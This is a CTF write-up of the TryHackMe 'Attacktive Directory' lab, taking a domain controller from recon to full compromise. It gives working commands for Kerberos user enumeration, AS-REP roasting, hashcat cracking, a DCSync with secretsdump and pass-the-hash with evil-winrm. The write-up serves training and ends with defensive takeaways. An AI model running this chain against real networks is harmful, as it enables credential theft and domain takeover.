# Day 2: TryHackMe — Attacktive Directory

Full compromise of an Active Directory domain controller, starting from nothing but an IP, ending with Administrator access via DCSync + Pass-the-Hash.

## 1. Initial Enumeration

Nmap scan against the target revealed the standard AD service footprint: DNS (53), Kerberos (88), RPC (135), NetBIOS (139), LDAP (389), SMB (445).

![nmap scan](../images/attacktive-01-nmap.png)

Added the domain to `/etc/hosts` for proper name resolution (Kerberos and several AD tools depend on resolving the domain name, not just the IP):

```bash
echo "10.66.183.19 spookysec.local" | sudo tee -a /etc/hosts
```

### SMB/NetBIOS enumeration

```bash
enum4linux -a 10.66.183.19
```

Retrieved the NetBIOS domain name: `SPOOKYSEC`.

![enum4linux](../images/attacktive-02-enum4linux.png)

**Note:** AD domains are commonly (and incorrectly) named with the `.local` TLD, which isn't a valid public TLD and conflicts with mDNS — a common misconfiguration worth flagging in any real assessment.

## 2. Kerberos User Enumeration

Used Kerbrute to enumerate valid domain usernames by abusing Kerberos pre-authentication responses — the KDC responds differently for valid vs invalid usernames, with no password required:

```bash
kerbrute userenum -d spookysec.local --dc 10.66.183.19 userlist.txt
```

![kerbrute userenum](../images/attacktive-03-kerbrute.png)

Two accounts stood out immediately: **`administrator`** and **`svc-admin`** (service accounts and the built-in Administrator are always worth flagging in an enumerated user list).

## 3. AS-REP Roasting

Queried the two standout accounts for Kerberos tickets with no credentials, targeting accounts that might have "Does not require Pre-Authentication" set:

```bash
impacket-GetNPUsers spookysec.local/ -usersfile targeted-users.txt -no-pass -dc-ip 10.66.183.19
```

`svc-admin` returned a crackable hash — pre-auth was disabled on this account, meaning anyone can request a TGT for it without proving identity first.

![GetNPUsers hash](../images/attacktive-04-getnpusers.png)

**Hash type:** Kerberos 5, etype 23, AS-REP
**Hashcat mode:** `18200`

Cracked offline with the provided wordlist:

```bash
hashcat -m 18200 asrep.hash passwordlist.txt
```

![hashcat crack](../images/attacktive-05-hashcat.png)

**Result:** `svc-admin` password recovered.

## 4. SMB Share Enumeration

With valid creds, enumerated available shares:

```bash
smbclient -L //10.66.183.19 -U svc-admin%<password>
```

![smbmap shares](../images/attacktive-06-smbmap.png)

A non-default share named `backup` was accessible. Connected and pulled a text file:

```bash
smbclient //10.66.183.19/backup -U svc-admin%<password>
> get <filename>
```

File contents were Base64-encoded. Decoded:

```bash
echo "<encoded-string>" | base64 -d
```

![decoded creds](../images/attacktive-07-decode.png)

**Result:** credentials for a `backup` user account.

## 5. DRSUAPI / DCSync via the Backup Account

The `backup` account's name is a strong hint: it's a backup account **for the Domain Controller itself**, with replication rights (`Get-Changes` / `Get-Changes-All`) normally reserved for domain controllers. This lets it pull a full copy of AD's password database (NTDS.dit) over the wire — no local file access needed.

```bash
impacket-secretsdump spookysec.local/backup:<password>@10.66.183.19
```

secretsdump's output confirms the method used:
```
[*] Using the DRSUAPI method to get NTDS.DIT secrets
```

![secretsdump DRSUAPI](../images/attacktive-08-secretsdump.png)

**Method:** **DRSUAPI** — the MS-DRSR replication interface, invoked via secretsdump to perform what's commonly called a **DCSync** attack. It's not a software vulnerability but a permissions misconfiguration: a non-DC account was granted DC-level replication rights.

**Result:** full NTLM hash dump for every domain account, including Administrator.

## 6. Pass-the-Hash to Administrator

With the Administrator's NTLM hash alone, no plaintext password needed — NTLM authentication only requires the hash:

```bash
evil-winrm -i 10.66.183.19 -u Administrator -H <ntlm-hash>
```

(`svc-admin` and `backup` aren't in the "Remote Management Users" group, so direct WinRM login fails for them with a `WinRMAuthorizationError` — but once in as Administrator, their desktop files are readable directly.)

![evil-winrm administrator](../images/attacktive-09-evilwinrm.png)

Retrieved flags from each user's Desktop:
```
type C:\Users\svc-admin\Desktop\*.txt
type C:\Users\backup\Desktop\*.txt
type C:\Users\Administrator\Desktop\*.txt
```

- `svc-admin` flag: [REDACTED]
- `backup` flag: [REDACTED]
- `Administrator` flag: [REDACTED]

## Attack Chain Summary

```
Nmap recon → SMB/Kerberos enum → username list
    → AS-REP roast svc-admin → crack password
    → SMB share access → decode backup creds
    → RSUAPI/DCSync as backup → dump all domain hashes
    → Pass-the-Hash as Administrator → full domain compromise
```

## Takeaways

- Accounts with Kerberos pre-auth disabled are trivially roastable with zero credentials.
- Default/weak shares (like an open `backup` share) are an easy pivot point.
- Giving a non-DC account DCSync rights is equivalent to giving it domain admin.
- NTLM hashes alone are sufficient for authentication — password rotation without hash rotation doesn't fully remediate a breach.